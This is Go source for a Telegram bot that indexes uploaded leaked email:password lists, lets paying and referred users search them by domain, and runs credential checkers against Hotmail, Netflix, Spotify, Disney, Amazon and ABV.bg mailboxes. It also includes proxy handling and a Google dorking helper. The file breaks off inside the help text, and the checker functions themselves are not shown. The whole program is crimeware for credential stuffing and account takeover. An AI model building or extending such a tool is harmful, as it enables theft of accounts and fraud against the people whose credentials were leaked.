package main

import (
	"archive/zip"
	"bufio"
	"context"
	"database/sql"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strings"
	"sync"
	"time"

	tgbotapi "github.com/go-telegram-bot-api/telegram-bot-api/v5"
	_ "github.com/mattn/go-sqlite3"
	"golang.org/x/net/proxy"
)

const (
	DataFile       = "data.txt"
	IndexDB        = "index.db"
	ResultsDir     = "results"
	UploadsDir     = "uploads"
	MaxResults     = 50000 // Max lines to return
	OwnerID        = 864846486
	CreditsPerRef  = 4
	UsersDB        = "users.db"
)

// Upload statistics
type UploadStats struct {
	mu          sync.Mutex
	TotalFiles  int
	TotalLines  int64
	TotalSize   int64
	LastUpload  time.Time
}

// Individual uploaded file tracking
type UploadedFile struct {
	ID        string    `json:"id"`
	Filename  string    `json:"filename"`
	Platform  string    `json:"platform"`  // pixeldrain, transfer.it, mega, direct, file
	Size      int64     `json:"size"`
	Lines     int64     `json:"lines"`
	UploadedAt time.Time `json:"uploaded_at"`
}

var uploadStats = &UploadStats{}
var defaultDomains = []string{
	"linkjust.com",
	"ipweb.pro",
	"ipweb.ru",
	"partners.dub.co",
	"app.dub.co",
	"e-task.com",
	"minepi.com",
	"dash.bytelixir.com",
	"savastan0.tools",
}
var defaultDomainsFile = "default_domains.txt"
var uploadedFiles []UploadedFile
var uploadedFilesMu sync.Mutex
var userStates sync.Map // chatID -> state
var checkerSessions sync.Map // chatID -> CheckerSession
var inboxerSessions sync.Map // chatID -> InboxerSession

// Checker session
type CheckerSession struct {
	Service    string
	Credentials []string
	Results    CheckerResults
	Running    bool
	Cancelled  bool
}

// Inboxer session
type InboxerSession struct {
	Running   bool
	Cancelled bool
}

type CheckerResults struct {
	Valid   []string
	Invalid []string
	Custom  []string
	Errors  []string
}
var usersDB *sql.DB

var botToken string

// Track bot text messages for admin (to allow clearing)
var botTextMessages sync.Map // chatID -> []int (message IDs)

// MEGA session storage
var megaSessions sync.Map // userID -> MegaSession
var megaFilesCache sync.Map // userID -> []MegaFile

type MegaSession struct {
	ConfigPath string
	Email      string
	LoggedIn   bool
}

type MegaFile struct {
	Handle   string
	Name     string
	Path     string
	Size     int64
	IsFolder bool
}

// sendTextAndDelete sends a text message and deletes it after 10 seconds
// Only use for MessageConfig (text messages), not documents
func sendTextAndDelete(bot *tgbotapi.BotAPI, msg tgbotapi.MessageConfig) (tgbotapi.Message, error) {
	sentMsg, err := bot.Send(msg)
	if err == nil && sentMsg.MessageID != 0 {
		// Track message for admin chat (for /cleartext command)
		if msg.ChatID == OwnerID {
			trackBotMessage(msg.ChatID, sentMsg.MessageID)
		}
		go func(chatID int64, msgID int) {
			time.Sleep(10 * time.Second)
			deleteMsg := tgbotapi.NewDeleteMessage(chatID, msgID)
			bot.Request(deleteMsg)
			// Remove from tracking after deletion
			untrackBotMessage(chatID, msgID)
		}(sentMsg.Chat.ID, sentMsg.MessageID)
	}
	return sentMsg, err
}

// trackBotMessage adds a message ID to the tracking list
func trackBotMessage(chatID int64, msgID int) {
	val, _ := botTextMessages.LoadOrStore(chatID, &sync.Mutex{})
	mu := val.(*sync.Mutex)
	mu.Lock()
	defer mu.Unlock()
	
	idsVal, _ := botTextMessages.Load(fmt.Sprintf("%d_ids", chatID))
	var ids []int
	if idsVal != nil {
		ids = idsVal.([]int)
	}
	ids = append(ids, msgID)
	botTextMessages.Store(fmt.Sprintf("%d_ids", chatID), ids)
}

// untrackBotMessage removes a message ID from tracking
func untrackBotMessage(chatID int64, msgID int) {
	val, ok := botTextMessages.Load(chatID)
	if !ok {
		return
	}
	mu := val.(*sync.Mutex)
	mu.Lock()
	defer mu.Unlock()
	
	idsVal, _ := botTextMessages.Load(fmt.Sprintf("%d_ids", chatID))
	if idsVal == nil {
		return
	}
	ids := idsVal.([]int)
	for i, id := range ids {
		if id == msgID {
			ids = append(ids[:i], ids[i+1:]...)
			break
		}
	}
	botTextMessages.Store(fmt.Sprintf("%d_ids", chatID), ids)
}

// clearBotTextMessages deletes all tracked text messages in admin chat
func clearBotTextMessages(bot *tgbotapi.BotAPI, chatID int64) {
	idsVal, ok := botTextMessages.Load(fmt.Sprintf("%d_ids", chatID))
	if !ok || idsVal == nil {
		bot.Send(tgbotapi.NewMessage(chatID, "No tracked messages to delete"))
		return
	}
	
	ids := idsVal.([]int)
	if len(ids) == 0 {
		bot.Send(tgbotapi.NewMessage(chatID, "No tracked messages to delete"))
		return
	}
	
	deleted := 0
	for _, msgID := range ids {
		deleteMsg := tgbotapi.NewDeleteMessage(chatID, msgID)
		_, err := bot.Request(deleteMsg)
		if err == nil {
			deleted++
		}
	}
	
	// Clear the tracking
	botTextMessages.Store(fmt.Sprintf("%d_ids", chatID), []int{})
	
	resultMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("✅ Deleted %d text messages", deleted))
	bot.Send(resultMsg)
}

func main() {
	botToken = os.Getenv("TELEGRAM_BOT_TOKEN")
	if botToken == "" {
		log.Fatal("TELEGRAM_BOT_TOKEN environment variable not set")
	}

	// Ensure directories exist
	os.MkdirAll(ResultsDir, 0755)
	os.MkdirAll(UploadsDir, 0755)

	// Initialize users database
	initUsersDB()

	// Load existing upload stats
	loadUploadStats()

	bot, err := tgbotapi.NewBotAPI(botToken)
	if err != nil {
		log.Panic(err)
	}

	log.Printf("Authorized on account %s", bot.Self.UserName)

	u := tgbotapi.NewUpdate(0)
	u.Timeout = 60

	updates := bot.GetUpdatesChan(u)

	for update := range updates {
		if update.CallbackQuery != nil {
			handleCallback(bot, update.CallbackQuery)
			continue
		}
		if update.Message == nil {
			continue
		}

		handleMessage(bot, update.Message)
	}
}

// ============ USER & REFERRAL SYSTEM ============

func initUsersDB() {
	var err error
	usersDB, err = sql.Open("sqlite3", UsersDB)
	if err != nil {
		log.Fatal(err)
	}
	
	_, err = usersDB.Exec(`
		CREATE TABLE IF NOT EXISTS users (
			user_id INTEGER PRIMARY KEY,
			username TEXT,
			search_credits INTEGER DEFAULT 0,
			total_searches INTEGER DEFAULT 0,
			referred_by INTEGER DEFAULT 0,
			referral_count INTEGER DEFAULT 0,
			created_at DATETIME DEFAULT CURRENT_TIMESTAMP
		)
	`)
	if err != nil {
		log.Fatal(err)
	}
	
	// Create search history table
	_, err = usersDB.Exec(`
		CREATE TABLE IF NOT EXISTS search_history (
			id INTEGER PRIMARY KEY AUTOINCREMENT,
			user_id INTEGER,
			username TEXT,
			domain TEXT,
			searched_at DATETIME DEFAULT CURRENT_TIMESTAMP
		)
	`)
	if err != nil {
		log.Fatal(err)
	}
}

func isOwner(userID int64) bool {
	return userID == OwnerID
}

func getOrCreateUser(userID int64, username string) (credits int, isNew bool) {
	var existing int
	err := usersDB.QueryRow("SELECT search_credits FROM users WHERE user_id = ?", userID).Scan(&existing)
	if err == sql.ErrNoRows {
		// New user - give 3 free searches
		_, err = usersDB.Exec("INSERT INTO users (user_id, username, search_credits) VALUES (?, ?, 3)", userID, username)
		if err != nil {
			log.Printf("Error creating user: %v", err)
		}
		return 3, true
	}
	return existing, false
}

func getUserCredits(userID int64) int {
	if isOwner(userID) {
		return 999999
	}
	var credits int
	err := usersDB.QueryRow("SELECT search_credits FROM users WHERE user_id = ?", userID).Scan(&credits)
	if err != nil {
		return 0
	}
	return credits
}

func logSearch(userID int64, username string, domain string) {
	usersDB.Exec("INSERT INTO search_history (user_id, username, domain) VALUES (?, ?, ?)", userID, username, domain)
}

func useCredit(userID int64) bool {
	if isOwner(userID) {
		return true
	}
	result, err := usersDB.Exec("UPDATE users SET search_credits = search_credits - 1, total_searches = total_searches + 1 WHERE user_id = ? AND search_credits > 0", userID)
	if err != nil {
		return false
	}
	rows, _ := result.RowsAffected()
	return rows > 0
}

func addCredits(userID int64, amount int) {
	usersDB.Exec("UPDATE users SET search_credits = search_credits + ? WHERE user_id = ?", amount, userID)
}

func processReferral(newUserID int64, referrerID int64) bool {
	log.Printf("Processing referral: newUser=%d, referrer=%d", newUserID, referrerID)
	
	// Check referrer is not the same user
	if referrerID == newUserID {
		log.Printf("Referral failed: same user")
		return false
	}
	
	// Check if user was already referred
	var referredBy int64
	err := usersDB.QueryRow("SELECT referred_by FROM users WHERE user_id = ?", newUserID).Scan(&referredBy)
	if err != nil {
		log.Printf("Referral failed: can't find new user: %v", err)
		return false
	}
	if referredBy != 0 {
		log.Printf("Referral failed: already referred by %d", referredBy)
		return false
	}
	
	// Create referrer if doesn't exist
	usersDB.Exec("INSERT OR IGNORE INTO users (user_id, username, search_credits) VALUES (?, '', 3)", referrerID)
	
	// Update new user's referred_by
	_, err = usersDB.Exec("UPDATE users SET referred_by = ? WHERE user_id = ?", referrerID, newUserID)
	if err != nil {
		log.Printf("Referral failed: update referred_by: %v", err)
		return false
	}
	
	// Give referrer credits
	_, err = usersDB.Exec("UPDATE users SET search_credits = search_credits + ?, referral_count = referral_count + 1 WHERE user_id = ?", CreditsPerRef, referrerID)
	if err != nil {
		log.Printf("Referral failed: add credits: %v", err)
		return false
	}
	
	// Give new user bonus credits for using referral
	usersDB.Exec("UPDATE users SET search_credits = search_credits + 3 WHERE user_id = ?", newUserID)
	
	log.Printf("Referral SUCCESS: %d referred by %d", newUserID, referrerID)
	return true
}

func getReferralStats(userID int64) (referralCount int, totalCreditsEarned int) {
	usersDB.QueryRow("SELECT referral_count FROM users WHERE user_id = ?", userID).Scan(&referralCount)
	return referralCount, referralCount * CreditsPerRef
}

// ============ END USER & REFERRAL SYSTEM ============

func handleCallback(bot *tgbotapi.BotAPI, callback *tgbotapi.CallbackQuery) {
	chatID := callback.Message.Chat.ID
	log.Printf("Callback from %d: %s", chatID, callback.Data)

	// Answer callback to remove loading state
	bot.Send(tgbotapi.NewCallback(callback.ID, ""))

	switch callback.Data {
	case "help_search":
		msg := tgbotapi.NewMessage(chatID, "🔍 Enter domain to search:")
		msg.ReplyMarkup = tgbotapi.ForceReply{ForceReply: true, Selective: true}
		sendTextAndDelete(bot, msg)
		// Store state that user is searching
		userStates.Store(chatID, "waiting_search")
	case "help_upload":
		msg := tgbotapi.NewMessage(chatID, "📤 Enter URL to upload from:")
		msg.ReplyMarkup = tgbotapi.ForceReply{ForceReply: true, Selective: true}
		sendTextAndDelete(bot, msg)
		userStates.Store(chatID, "waiting_upload")
	case "cmd_stats":
		sendStatistics(bot, chatID)
	case "cmd_clean":
		// Send confirmation
		msg := tgbotapi.NewMessage(chatID, "⚠️ *Are you sure you want to delete ALL data?*")
		msg.ParseMode = "Markdown"
		keyboard := tgbotapi.NewInlineKeyboardMarkup(
			tgbotapi.NewInlineKeyboardRow(
				tgbotapi.NewInlineKeyboardButtonData("✅ Yes, Delete", "confirm_clean"),
				tgbotapi.NewInlineKeyboardButtonData("❌ Cancel", "cancel_clean"),
			),
		)
		msg.ReplyMarkup = keyboard
		sendTextAndDelete(bot, msg)
	case "confirm_clean":
		cleanAllData(bot, chatID)
	case "cancel_clean":
		sendText(bot, chatID, "❌ Cancelled")
	case "single_email":
		editMsg := tgbotapi.NewEditMessageText(chatID, callback.Message.MessageID, "📧 *Search by Email*\n\nEnter domain to search (will find all emails and search each):")
		editMsg.ParseMode = "Markdown"
		bot.Send(editMsg)
		userStates.Store(chatID, "waiting_single_email")
	case "single_password":
		editMsg := tgbotapi.NewEditMessageText(chatID, callback.Message.MessageID, "🔒 *Search by Password*\n\nEnter domain to search (will find all passwords and search each):")
		editMsg.ParseMode = "Markdown"
		bot.Send(editMsg)
		userStates.Store(chatID, "waiting_single_password")
	case "cmd_help":
		sendCommands(bot, chatID)
	case "mega_cancel":
		editMsg := tgbotapi.NewEditMessageText(chatID, callback.Message.MessageID, "❌ Cancelled")
		bot.Send(editMsg)
	case "checker_hotmail":
		handleCheckerCallback(bot, chatID, "hotmail")
	case "checker_netflix":
		handleCheckerCallback(bot, chatID, "netflix")
	case "checker_spotify":
		handleCheckerCallback(bot, chatID, "spotify")
	case "checker_disney":
		handleCheckerCallback(bot, chatID, "disney")
	case "checker_amazon":
		handleCheckerCallback(bot, chatID, "amazon")
	case "checker_cancel":
		if sess, ok := checkerSessions.Load(chatID); ok {
			s := sess.(CheckerSession)
			s.Cancelled = true
			checkerSessions.Store(chatID, s)
		}
	case "inboxer_start":
		handleInboxerCallback(bot, chatID)
	case "inboxer_cancel":
		if sess, ok := inboxerSessions.Load(chatID); ok {
			s := sess.(InboxerSession)
			s.Cancelled = true
			inboxerSessions.Store(chatID, s)
		}
	case "default_search":
		go searchDefaultDomains(bot, chatID, callback.From.ID)
	case "default_edit":
		showDefaultDomains(bot, chatID)
	case "default_add":
		msgObj := tgbotapi.NewMessage(chatID, "➕ *Add Domain to Default*\n\nEnter domain to add:")
		msgObj.ParseMode = "Markdown"
		sendTextAndDelete(bot, msgObj)
		userStates.Store(chatID, "waiting_addtodefault")
	case "default_del":
		showDeleteDomainMenu(bot, chatID)
	default:
		// Handle MEGA file download callbacks
		if strings.HasPrefix(callback.Data, "mega_dl_") {
			go handleMegaFileDownload(bot, chatID, callback.Message.MessageID, callback.Data, callback.From.ID)
		}
		// Handle clean individual file callbacks
		if strings.HasPrefix(callback.Data, "clean_file_") {
			fileID := strings.TrimPrefix(callback.Data, "clean_file_")
			go handleCleanSingleFile(bot, chatID, callback.Message.MessageID, fileID)
		}
		// Handle delete domain callbacks
		if strings.HasPrefix(callback.Data, "deldomain_") {
			domain := strings.TrimPrefix(callback.Data, "deldomain_")
			deleteDefaultDomain(bot, chatID, domain)
		}
	}
}

func handleMessage(bot *tgbotapi.BotAPI, msg *tgbotapi.Message) {
	text := strings.TrimSpace(msg.Text)
	chatID := msg.Chat.ID
	
	// Debug log
	if text != "" {
		log.Printf("Message from %d: %q", chatID, text)
	}

	// Check if user sent a document (file)
	if msg.Document != nil {
		// Check if waiting for specific file
		if state, ok := userStates.Load(chatID); ok {
			stateStr := state.(string)
			switch {
			case stateStr == "waiting_abv_file":
				userStates.Delete(chatID)
				go handleABVBulkFile(bot, msg)
				return
			case stateStr == "waiting_proxy_file":
				userStates.Delete(chatID)
				go handleProxyFileUpload(bot, msg)
				return
			case strings.HasPrefix(stateStr, "waiting_checker_"):
				service := strings.TrimPrefix(stateStr, "waiting_checker_")
				userStates.Delete(chatID)
				go handleCheckerFile(bot, msg, service)
				return
			case stateStr == "waiting_inboxer":
				userStates.Delete(chatID)
				go handleInboxerFile(bot, msg)
				return
			}
		}
		// Store file for later use (split/abvbulk)
		go handleGenericFile(bot, msg)
		return
	}

	// Check if replying to a file message with /split or /abvbulk
	if msg.ReplyToMessage != nil && msg.ReplyToMessage.Document != nil {
		if text == "/split" {
			go handleSplitFile(bot, msg.ReplyToMessage, chatID)
			return
		}
		if text == "/abvbulk" {
			msgObj := tgbotapi.NewMessage(chatID, "🔍 Enter search query (or `-` for no search):")
			msgObj.ParseMode = "Markdown"
			msgObj.ReplyMarkup = tgbotapi.ForceReply{ForceReply: true, Selective: true}
			sendTextAndDelete(bot, msgObj)
			// Store the file message ID for later
			userStates.Store(chatID, "waiting_abv_reply_query")
			abvReplyFiles.Store(chatID, msg.ReplyToMessage)
			return
		}
	}

	// Check if user is in a state (waiting for input)
	if state, ok := userStates.Load(chatID); ok {
		userStates.Delete(chatID)
		switch state.(string) {
		case "waiting_search":
			if strings.Contains(text, ",") {
				go searchMultipleDomains(bot, chatID, text, msg.From.ID)
			} else {
				go searchDomain(bot, chatID, text, msg.From.ID)
			}
			return
		case "waiting_upload":
			// Check if it's a special link type
			if strings.Contains(text, "pixeldrain.com") {
				go handlePixeldrainLinks(bot, chatID, text, msg.From.ID)
				return
			}
			if strings.Contains(text, "transfer.it/t/") {
				go handleTransferItLinks(bot, chatID, text, msg.From.ID)
				return
			}
			if strings.Contains(text, "mega.nz") || strings.Contains(text, "mega.co.nz") || strings.Contains(text, "userstorage.mega.co.nz") {
				go handleMegaLink(bot, chatID, text, msg.From.ID)
				return
			}
			go uploadFromURL(bot, chatID, text)
			return
		case "waiting_single":
			go singlePasswordSearch(bot, chatID, text, msg.From.ID)
			return
		case "waiting_single_email":
			go singleEmailSearch(bot, chatID, text, msg.From.ID)
			return
		case "waiting_single_password":
			go singlePasswordSearch(bot, chatID, text, msg.From.ID)
			return
		case "waiting_abv":
			go handleABVCheck(bot, chatID, text, msg.From.ID)
			return
		case "waiting_abv_query":
			go handleABVBulkQuery(bot, chatID, text)
			return
		case "waiting_abv_reply_query":
			go handleABVReplyQuery(bot, chatID, text)
			return
		}
		// Handle checker states
		stateStr := state.(string)
		log.Printf("State for %d: %s", chatID, stateStr)
		if strings.HasPrefix(stateStr, "waiting_checker_") {
			log.Printf("Handling checker input for %d, service: %s", chatID, strings.TrimPrefix(stateStr, "waiting_checker_"))
			service := strings.TrimPrefix(stateStr, "waiting_checker_")
			// Delete user input message to keep chat clean
			deleteMsg := tgbotapi.NewDeleteMessage(chatID, msg.MessageID)
			bot.Request(deleteMsg)
			go handleCheckerInput(bot, chatID, service, text)
			return
		}
		// Handle inboxer state
		if stateStr == "waiting_inboxer" {
			deleteMsg := tgbotapi.NewDeleteMessage(chatID, msg.MessageID)
			bot.Request(deleteMsg)
			go handleInboxerInput(bot, chatID, text)
			return
		}
		// Handle dork state
		if stateStr == "waiting_dork" {
			go handleDorkSearch(bot, chatID, text)
			return
		}
		// Handle addtodefault state
		if stateStr == "waiting_addtodefault" {
			addDefaultDomain(bot, chatID, text)
			return
		}
	}

	switch {
	case text == "/start" || strings.HasPrefix(text, "/start "):
		handleStart(bot, msg)
	case text == "/cmds" || text == "/help" || text == "/cmd" || text == "❓ Help":
		sendCommands(bot, chatID)
	case text == "/statistic" || text == "/stats" || text == "📊 Statistics" || text == "📊 Stats":
		sendStatistics(bot, chatID)
	case text == "/single" || text == "🔑 Single":
		msg := tgbotapi.NewMessage(chatID, "🔑 *Single Search*\n\nChoose search type:")
		msg.ParseMode = "Markdown"
		keyboard := tgbotapi.NewInlineKeyboardMarkup(
			tgbotapi.NewInlineKeyboardRow(
				tgbotapi.NewInlineKeyboardButtonData("📧 By Email", "single_email"),
				tgbotapi.NewInlineKeyboardButtonData("🔒 By Password", "single_password"),
			),
			tgbotapi.NewInlineKeyboardRow(
				tgbotapi.NewInlineKeyboardButtonData("❌ Cancel", "cancel_clean"),
			),
		)
		msg.ReplyMarkup = keyboard
		bot.Send(msg) // No auto-delete for single menu
	case text == "/clean" || text == "🗑 Clean":
		confirmClean(bot, chatID)
	case text == "🔍 Search" || text == "/search":
		msg := tgbotapi.NewMessage(chatID, "🔍 Enter domain to search:\n\n_Example: gmail.com or gmail.com,yahoo.com_")
		msg.ParseMode = "Markdown"
		msg.ReplyMarkup = tgbotapi.ForceReply{ForceReply: true, Selective: true}
		sendTextAndDelete(bot, msg)
		userStates.Store(chatID, "waiting_search")
	case text == "📤 Upload" || text == "📝 Upload":
		msg := tgbotapi.NewMessage(chatID, "📤 Enter URL or send a file directly:\n\n_Example: https://example.com/data.txt_")
		msg.ParseMode = "Markdown"
		msg.ReplyMarkup = tgbotapi.ForceReply{ForceReply: true, Selective: true}
		bot.Send(msg) // No auto-delete for upload
		userStates.Store(chatID, "waiting_upload")
	case text == "🌐 Proxy":
		handleProxyCommand(bot, chatID, msg.From.ID)
	case text == "📝 Index Data":
		go rebuildIndex(bot, chatID)
	case text == "/download" || text == "/backup":
		go sendProjectBackup(bot, chatID)
	case strings.HasPrefix(text, "/upload "):
		url := strings.TrimPrefix(text, "/upload ")
		url = strings.TrimSpace(url)
		if url == "" {
			sendText(bot, chatID, "❌ Usage: /upload <url>")
			return
		}
		go uploadFromURL(bot, chatID, url)
	case text == "/upload":
		sendText(bot, chatID, "📤 Usage: /upload <url>\n\nExample: /upload https://example.com/data.txt")
	case strings.HasPrefix(text, "/url "):
		query := strings.TrimPrefix(text, "/url ")
		query = strings.TrimSpace(query)
		if query == "" {
			sendText(bot, chatID, "❌ Usage: /url example.com")
			return
		}
		// Check if multiple domains (comma separated)
		if strings.Contains(query, ",") {
			go searchMultipleDomains(bot, chatID, query, msg.From.ID)
		} else {
			searchDomain(bot, chatID, query, msg.From.ID)
		}
	case text == "/url":
		sendText(bot, chatID, "📝 Usage:\n/url example.com\n/url domain1.com,domain2.com,domain3.com")
	case text == "/ref" || text == "/referral":
		sendReferralInfo(bot, chatID, msg.From.ID, msg.From.UserName)
	case text == "/credits" || text == "/balance":
		sendCreditsInfo(bot, chatID, msg.From.ID)
	case strings.HasPrefix(text, "/addcredits "):
		if isOwner(msg.From.ID) {
			handleAddCredits(bot, chatID, text)
		}
	case text == "/history":
		if isOwner(msg.From.ID) {
			go sendSearchHistory(bot, chatID)
		}
	case text == "/delhistory":
		if isOwner(msg.From.ID) {
			deleteSearchHistory(bot, chatID)
		}
	case text == "/cleartext":
		if isOwner(msg.From.ID) {
			go clearBotTextMessages(bot, chatID)
		}
	case text == "/ok":
		if isOwner(msg.From.ID) {
			go sendDeploymentPackage(bot, chatID)
		}
	case text == "/abv" || text == "📧 ABV Check":
		msg := tgbotapi.NewMessage(chatID, "📧 *ABV.bg Inbox Checker*\n\nEnter credentials in format:\n`email:password:search_query`\n\nExample:\n`user@abv.bg:mypass123:paypal`")
		msg.ParseMode = "Markdown"
		msg.ReplyMarkup = tgbotapi.ForceReply{ForceReply: true, Selective: true}
		sendTextAndDelete(bot, msg)
		userStates.Store(chatID, "waiting_abv")
	case text == "/abvbulk" || text == "📧 ABV Bulk":
		msg := tgbotapi.NewMessage(chatID, "📧 *ABV.bg Bulk Checker*\n\nSend a file with credentials:\n`email:password`\n\nOne per line. Then provide search query.")
		msg.ParseMode = "Markdown"
		sendTextAndDelete(bot, msg)
		userStates.Store(chatID, "waiting_abv_file")
	// MEGA Commands
	case strings.HasPrefix(text, "/megalogin"):
		if text == "/megalogin" {
			sendText(bot, chatID, "❌ Usage: /megalogin <email> <password>")
		} else {
			go handleMegaLogin(bot, chatID, text, msg.From.ID)
		}
	case text == "/megalogout":
		go handleMegaLogout(bot, chatID, msg.From.ID)
	case text == "/megafiles":
		go handleMegaFiles(bot, chatID, msg.From.ID)
	case text == "/proxy":
		handleProxyCommand(bot, chatID, msg.From.ID)
	case text == "/dork" || text == "🔍 Dork":
		msg := tgbotapi.NewMessage(chatID, "🔍 *Google Dorking Tool*\n\nEnter your dork query:\n\nExamples:\n`inurl:admin.php`\n`site:*.edu inurl:login`\n`filetype:sql \"password\"`")
		msg.ParseMode = "Markdown"
		sendTextAndDelete(bot, msg)
		userStates.Store(chatID, "waiting_dork")
	case text == "/checker" || text == "🔐 Checker":
		sendCheckerMenu(bot, chatID)
	case text == "/stopchecker":
		stopChecker(bot, chatID)
	case text == "/default" || text == "🎯 Default":
		showDefaultMenu(bot, chatID)
	case text == "/editdefault":
		if isOwner(msg.From.ID) {
			showDefaultDomains(bot, chatID)
		}
	case text == "/addtodefault":
		if isOwner(msg.From.ID) {
			msg := tgbotapi.NewMessage(chatID, "➕ *Add Domain to Default*\n\nEnter domain to add:")
			msg.ParseMode = "Markdown"
			sendTextAndDelete(bot, msg)
			userStates.Store(chatID, "waiting_addtodefault")
		}
	case text == "/delfromdefault":
		if isOwner(msg.From.ID) {
			showDeleteDomainMenu(bot, chatID)
		}
	case strings.HasPrefix(text, "/addtodefault "):
		if isOwner(msg.From.ID) {
			domain := strings.TrimPrefix(text, "/addtodefault ")
			addDefaultDomain(bot, chatID, strings.TrimSpace(domain))
		}
	case strings.HasPrefix(text, "/delfromdefault "):
		if isOwner(msg.From.ID) {
			domain := strings.TrimPrefix(text, "/delfromdefault ")
			deleteDefaultDomain(bot, chatID, strings.TrimSpace(domain))
		}
	default:
		// Check for MEGA links
		if strings.Contains(text, "mega.nz") || strings.Contains(text, "mega.co.nz") || strings.Contains(text, "userstorage.mega.co.nz") {
			go handleMegaLink(bot, chatID, text, msg.From.ID)
			return
		}
		// Check for transfer.it links
		if strings.Contains(text, "transfer.it/t/") {
			go handleTransferItLinks(bot, chatID, text, msg.From.ID)
			return
		}
		// Check for Pixeldrain links
		if strings.Contains(text, "pixeldrain.com") {
			go handlePixeldrainLinks(bot, chatID, text, msg.From.ID)
			return
		}
		if strings.HasPrefix(text, "/") {
			sendText(bot, chatID, "❓ Unknown command. Use /cmds to see available commands.")
		}
	}
}

func handleStart(bot *tgbotapi.BotAPI, msg *tgbotapi.Message) {
	chatID := msg.Chat.ID
	userID := msg.From.ID
	username := msg.From.UserName
	
	// Check for referral code in /start ref_123456
	text := strings.TrimSpace(msg.Text)
	var refID int64
	if strings.HasPrefix(text, "/start ref_") {
		fmt.Sscanf(text, "/start ref_%d", &refID)
	}
	
	// Get or create user
	_, isNew := getOrCreateUser(userID, username)
	
	// Process referral if new user and has referrer
	if isNew && refID > 0 && refID != userID {
		if processReferral(userID, refID) {
			sendText(bot, chatID, "🎉 Welcome! You joined via referral. Your referrer earned 4 search credits!")
		}
	}
	
	sendWelcome(bot, chatID, userID)
}

func sendWelcome(bot *tgbotapi.BotAPI, chatID int64, userID int64) {
	credits := getUserCredits(userID)
	var text string
	var keyboard tgbotapi.ReplyKeyboardMarkup
	
	if isOwner(userID) {
		text = "🔍 *Welcome to Domain Searcher Bot!* ⚡\n\n👑 *Owner Mode* - Unlimited access\n\nUse the menu buttons below!"
		// Full keyboard for admin
		keyboard = tgbotapi.NewReplyKeyboard(
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("🔍 Search"),
				tgbotapi.NewKeyboardButton("🎯 Default"),
			),
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("📝 Upload"),
				tgbotapi.NewKeyboardButton("🔐 Checker"),
			),
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("📊 Stats"),
				tgbotapi.NewKeyboardButton("🔑 Single"),
			),
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("🌐 Proxy"),
				tgbotapi.NewKeyboardButton("❓ Help"),
			),
		)
	} else {
		text = fmt.Sprintf("🔍 *Welcome to Domain Searcher Bot!* ⚡\n\n💳 *Your Credits:* %d searches\n\n👥 Invite friends to earn credits!\nUse /ref to get your referral link\n\nUse the menu buttons below!", credits)
		// Limited keyboard for regular users
		keyboard = tgbotapi.NewReplyKeyboard(
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("🔍 Search"),
			),
		)
	}
	
	msgObj := tgbotapi.NewMessage(chatID, text)
	msgObj.ParseMode = "Markdown"
	keyboard.ResizeKeyboard = true
	msgObj.ReplyMarkup = keyboard
	sendTextAndDelete(bot, msgObj)
}

func sendReferralInfo(bot *tgbotapi.BotAPI, chatID int64, userID int64, username string) {
	// Ensure user exists
	getOrCreateUser(userID, username)
	
	refCount, totalEarned := getReferralStats(userID)
	credits := getUserCredits(userID)
	
	refLink := fmt.Sprintf("https://t.me/%s?start=ref_%d", bot.Self.UserName, userID)
	
	text := fmt.Sprintf(`👥 *Referral System*

🔗 *Your Referral Link:*
`+"`%s`"+`

🎁 *Rewards:*
• Each referral = %d search credits

📊 *Your Stats:*
• Total Referrals: %d
• Credits Earned: %d
• Current Balance: %d`, refLink, CreditsPerRef, refCount, totalEarned, credits)
	
	sendMarkdown(bot, chatID, text)
}

func sendCreditsInfo(bot *tgbotapi.BotAPI, chatID int64, userID int64) {
	if isOwner(userID) {
		sendMarkdown(bot, chatID, "👑 *Owner Mode*\n\nYou have unlimited credits!")
		return
	}
	credits := getUserCredits(userID)
	text := fmt.Sprintf(`💳 *Your Balance*

🔍 Search Credits: *%d*

👥 Need more? Use /ref to get your referral link!
Each friend = %d free searches`, credits, CreditsPerRef)
	sendMarkdown(bot, chatID, text)
}

func handleAddCredits(bot *tgbotapi.BotAPI, chatID int64, text string) {
	// /addcredits userID amount
	var targetID int64
	var amount int
	_, err := fmt.Sscanf(text, "/addcredits %d %d", &targetID, &amount)
	if err != nil {
		sendText(bot, chatID, "❌ Usage: /addcredits <userID> <amount>")
		return
	}
	addCredits(targetID, amount)
	sendText(bot, chatID, fmt.Sprintf("✅ Added %d credits to user %d", amount, targetID))
}

func sendSearchHistory(bot *tgbotapi.BotAPI, chatID int64) {
	rows, err := usersDB.Query("SELECT user_id, username, domain, searched_at FROM search_history ORDER BY searched_at DESC")
	if err != nil {
		sendText(bot, chatID, "❌ Error fetching history")
		return
	}
	defer rows.Close()
	
	// Create temp file
	historyFile := filepath.Join(ResultsDir, fmt.Sprintf("search_history_%d.txt", time.Now().Unix()))
	f, err := os.Create(historyFile)
	if err != nil {
		sendText(bot, chatID, "❌ Error creating file")
		return
	}
	
	count := 0
	for rows.Next() {
		var userID int64
		var username, domain, searchedAt string
		rows.Scan(&userID, &username, &domain, &searchedAt)
		f.WriteString(fmt.Sprintf("%s | @%s (%d) | %s\n", searchedAt, username, userID, domain))
		count++
	}
	f.Close()
	
	if count == 0 {
		os.Remove(historyFile)
		sendText(bot, chatID, "💭 No search history yet")
		return
	}
	
	// Send file
	doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(historyFile))
	doc.Caption = fmt.Sprintf("📜 Search History - %d searches", count)
	bot.Send(doc)
	
	os.Remove(historyFile)
}

func deleteSearchHistory(bot *tgbotapi.BotAPI, chatID int64) {
	_, err := usersDB.Exec("DELETE FROM search_history")
	if err != nil {
		sendText(bot, chatID, "❌ Error deleting history")
		return
	}
	sendText(bot, chatID, "✅ Search history deleted")
}

func sendCommands(bot *tgbotapi.BotAPI, chatID int64) {
	msg := `📋 *Available Commands:*

*🔍 Search:*
/url <domain> - Search for domain
/default - Search default domains
/single - Single email/password search

*📤 Upload:*
/upload <url> - Upload data from URL

*🔐 Tools:*
/checker - Credential checker
/dork - Google dorking tool
/proxy - Manage proxies
